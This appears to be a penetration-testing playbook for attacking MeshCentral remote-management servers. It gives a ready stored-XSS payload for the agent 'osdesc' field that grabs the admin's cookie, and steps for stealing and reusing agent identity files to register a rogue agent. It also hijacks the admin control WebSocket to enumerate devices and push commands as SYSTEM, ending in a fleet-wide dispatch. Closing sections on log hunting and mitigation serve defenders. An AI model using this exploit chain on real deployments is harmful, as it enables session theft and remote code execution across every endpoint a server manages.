# MeshCentral Field Playbook

## 1. Scope & Preconditions

| Item | Requirement |
|---|---|
| Target | MeshCentral server (admin UI) + at least one enrolled agent |
| Admin access | Valid admin session cookie (for dashboard testing) |
| Browser | Chrome/Firefox DevTools with WebSocket frame logging enabled |
| Agent path | `wss://<host>/agent.ashx` |
| Admin control path | `wss://<host>/control.ashx` |
| Local foothold | Shell on a managed endpoint (for identity extraction step) |
| Version note | Stored XSS via `osdesc` affects releases **< 1.1.60**; 1.1.60+ patched |

Treat MeshCentral as an RMM control plane, not a plain web app: one browser-side bug in the dashboard can become fleet-wide command execution because the product already exposes legitimate remote execution.

**Fingerprint endpoints**

```bash
curl -skI https://<host>/ | grep -iE 'server|meshcentral'
curl -sk https://<host>/control.ashx -o /dev/null -w '%{http_code}\n'
curl -sk https://<host>/agent.ashx   -o /dev/null -w '%{http_code}\n'
```

---

## 2. Agent-Controlled Metadata → Stored XSS

**When to use:** You control an enrolled agent (or its metadata channel) and want to test whether agent-supplied attributes reach the admin origin unescaped.

**Preconditions:** Ability to run as/impersonate an agent (see §3), or a self-enrolled rogue agent. Admin must open the affected device panel for impact.

**Actions**

1. Enumerate agent-fed metadata fields as candidates: device name, OS description, volume labels, sensor names, and similar agent-reported attributes.
2. Inject a harmless marker payload into the OS description (`osdesc`) field of the `coreinfo` message sent by your agent.
3. Have an admin open Device Details / the node panel for that device.
4. Observe whether the marker executes in the admin origin (`location.origin` = the MeshCentral host).

**Payload (inline in `coreinfo` osdesc)**

```html
<img src=x onerror="fetch(location.origin+'/'+document.cookie)">
```

**Escalation primitive (same-origin JS in admin console)**

```javascript
const ws = new WebSocket(location.origin.replace(/^http/, 'ws') + '/control.ashx')
```

**Also test:** sharing dialogs, file-browser metadata, permission dialogs, and any other admin surface that renders agent-supplied strings.

---

## 3. Agent Identity Extraction & Impersonation

**When to use:** You have a low-privileged shell on a managed endpoint and want to hijack the enrolled node's identity to reach the server as that agent.

**Preconditions:** Local user can read `MeshAgent.msh` / `MeshAgent.db`. Verified vulnerable in older MeshCentral versions where these files were world-readable to local users — check ACLs before assuming.

**Actions**

1. Locate agent install directory and identity files.

```bash
dir /s /b C:\Program Files\MeshCentral\MeshAgent.msh
dir /s /b C:\ProgramData\MeshCentral\MeshAgent.db
icacls "C:\Program Files\MeshCentral\MeshAgent.msh"
```

2. Extract identity material (server URL, MeshID/ServerID/NodeID, agent cert, private key).

```bash
uv run extract_agent_identity.py /path/to/MeshCentral/ -o client.json
```

3. Confirm contents expose the tenant/node identifiers.

```bash
python3 -c "import json;d=json.load(open('client.json'));print(list(d.keys()))"
```

4. Re-register the node as a rogue agent against the same server.

```bash
uv run rogue_agent.py -s mesh.lab.local --identity client.json
```

5. Verify the server accepts the node and treat it as a trusted agent.

**Generalized lesson:** any RMM/MDM agent that stores tenant identifiers, node identity, or client certs/keys in locally readable files lets a local foothold escalate to remote impersonation.

---

## 4. Emulating the MeshAgent Handshake (`/agent.ashx`)

**When to use:** You need an authenticated agent channel without a valid agent identity, or want to script the full handshake.

**Preconditions:** Reachable `wss://<host>/agent.ashx`; ability to open raw TLS WebSocket.

**Actions**

1. Connect and recover the server TLS certificate hash.
2. Send **Cmd 1** with a nonce and the cert hash.
3. Send **Cmd 4** to trust the server / skip server signature validation.
4. Receive the server's **Cmd 1** nonce.
5. Send **Cmd 2** with the agent certificate and an RSA-SHA384 signature.
6. Send **Cmd 3** with agent info / metadata (this is where the `osdesc` XSS payload lands).
7. Wait for the server **Cmd 4** confirming authentication.
8. Update metadata fields post-authentication; they are rendered to admins.

**Commands reference**

| Cmd | Direction | Payload |
|---|---|---|
| 1 | agent → server | nonce + server cert hash |
| 2 | agent → server | agent cert + RSA-SHA384 signature |
| 3 | agent → server | agent info / metadata |
| 4 | agent → server | trust server / accept server cert |

---

## 5. Stored XSS → Privileged WebSocket API Abuse

**When to use:** You have JavaScript execution in the admin origin (via §2 or any other XSS) and want to drive the management plane with the victim admin's session.

**Preconditions:** Script runs in the MeshCentral admin origin; the browser attaches the admin session automatically to `wss://<host>/control.ashx`.

**Actions**

1. Open the privileged control channel from injected script.

```javascript
const ws = new WebSocket(location.origin.replace(/^http/, 'ws') + '/control.ashx')
```

2. Wait for the `serverinfo` message to confirm the session is authenticated and privileged.
3. Enumerate nodes visible to the session.

```javascript
ws.send(JSON.stringify({action:'nodes',responseid:'poc'}))
```

4. Pick a target `nodeId` from the response.
5. Dispatch remote commands through the management plane.

```javascript
ws.send(JSON.stringify({
  action:'runcommands',
  nodeids:[nodeId],
  type:0,
  cmds:'whoami > C:\\pwned.txt',
  runAsUser:0,
  responseid:'rce-'+nodeId
}))
```

6. Confirm execution on the target (file creation / output).

**Action field reference**

| Field | Meaning | Notes |
|---|---|---|
| `action:'nodes'` | enumerate devices | scope = everything the session can see |
| `action:'runcommands'` | dispatch remote command | the actual execution primitive |
| `type:0` | cmd / shell | use for plain commands |
| `type:2` | PowerShell | use for PS-specific syntax |
| `runAsUser:0` | SYSTEM / root | confirms privilege level of execution |
| `responseid` | correlation id | use unique values per action |

**Generalized lesson:** stored XSS in an RMM console ≈ authenticated API abuse. The platform already exposes privileged operator actions; you only need to borrow the session.

---

## 6. Traffic Capture & Replay

**When to use:** You want to build the action vocabulary of a deployment (what `runcommands`, `nodes`, file ops, etc. look like) without triggering them, or you want to replay a captured action set with modified fields.

**Preconditions:** Browser DevTools → Network → WS; or a proxy with WebSocket support (mitmproxy, Burp extension).

**Actions**

1. Filter DevTools Network tab for `WS` and select `/control.ashx` (and `/agent.ashx`).
2. Enable "Frames" logging; capture the JSON action sequence for a normal admin operation.
3. Save each frame as a standalone JSON line for replay.
4. Edit the replay file: change `nodeids`, `cmds`, `type`, `runAsUser`, `responseid`.
5. Replay from an authenticated browser context (DevTools console) or with `websocat` after attaching session headers.

```javascript
// replay helper
ws.send(JSON.stringify({action:'nodes',responseid:'replay-1'}))
ws.send(JSON.stringify({action:'runcommands',nodeids:['<nodeid>'],type:2,cmds:'whoami',runAsUser:0,responseid:'replay-2'}))
```

---

## 7. Local ACL Review on Compromised Endpoints

**When to use:** You hold any local shell on a machine managed by MeshCentral and want to determine whether agent identity material is reachable by low-privileged users.

**Actions**

1. Enumerate the agent install path and identity files.
2. Read ACLs on `MeshAgent.msh` and `MeshAgent.db`.
3. Test readability as a non-admin local user.

```bash
ls -la /opt/meshcentral/agent/
sudo -u lowpriv cat /opt/meshcentral/agent/meshagent.msh
icacls "C:\Program Files\MeshCentral\MeshAgent.msh"
```

4. Record whether tenant/node identifiers, cert, or key material is world- or user-readable.

---

## 8. Detection & Hunting

**When to use:** Post-exploitation review of MeshCentral logs, or as a detection content pack for a defender.

**Log/AppLocker/Sysmon queries to run**

| Signal | Where to look |
|---|---|
| Unexpected `runcommands` | MeshCentral server logs, web server access log (WS upgrade requests) |
| `runAsUser:0` on new devices | server logs / EDR process events |
| One admin session enumerating many nodes immediately before command dispatch | server logs, `nodes` action volume |
| Demo artifacts | `whoami > C:\\pwned.txt` and similar in command logs, file creation on endpoints |
| Rogue agent registration | agent enrollment events, duplicate node identity |
| `osdesc` containing markup | agent metadata store, server-side metadata cache |

**Log hunting commands**

```bash
grep -rE 'runcommands|runAsUser|nodes' /var/log/meshcentral/ | tail -200
grep -rE '<script|onerror=|javascript:' /var/log/meshcentral/ | head
```

**Host-side artifact sweep**

```powershell
Get-ChildItem -Path C:\ -Recurse -Filter pwned.txt -ErrorAction SilentlyContinue
```

---

## 9. Mitigation Checks

- Confirm the deployment is on **1.1.60 or later**; versions below 1.1.60 are affected by the unsanitized `osdesc` stored XSS.
- Enforce least-privilege ACLs on `MeshAgent.msh` / `MeshAgent.db` (only SYSTEM and Administrators).
- Treat `runAsUser:0` remote execution as a privileged operation: alert on it, and restrict which admin roles may issue it.
- Sanitize agent-supplied metadata server-side before rendering in any admin surface (device details, sharing, file browser, permission dialogs).
- Log and alert on single sessions issuing `nodes` enumeration followed by `runcommands` to many device IDs.

---

## 10. Operator Checklist

- [ ] Fingerprint MeshCentral; inspect `/agent.ashx` and `/control.ashx`.
- [ ] Test agent-controlled fields (device name, `osdesc`, volume labels, sensor names) for stored XSS in every admin surface.
- [ ] Confirm the XSS executes in the admin origin and open `wss://<host>/control.ashx` from it.
- [ ] On a compromised endpoint, review ACLs on `MeshAgent.msh` and `MeshAgent.db`.
- [ ] Extract and reuse agent identity to confirm impersonation.
- [ ] Complete the Cmd 1/4/1/2/3/4 handshake if scripting an agent.
- [ ] Capture WS JSON frames; build the action vocabulary for the deployment.
- [ ] Verify whether remote execution permits SYSTEM/root (`runAsUser:0`, `type:0`/`type:2`).
- [ ] Test one command, then a fleet-wide dispatch, and measure blast radius.
- [ ] Leave clean coverage notes and detection signatures for the defender.
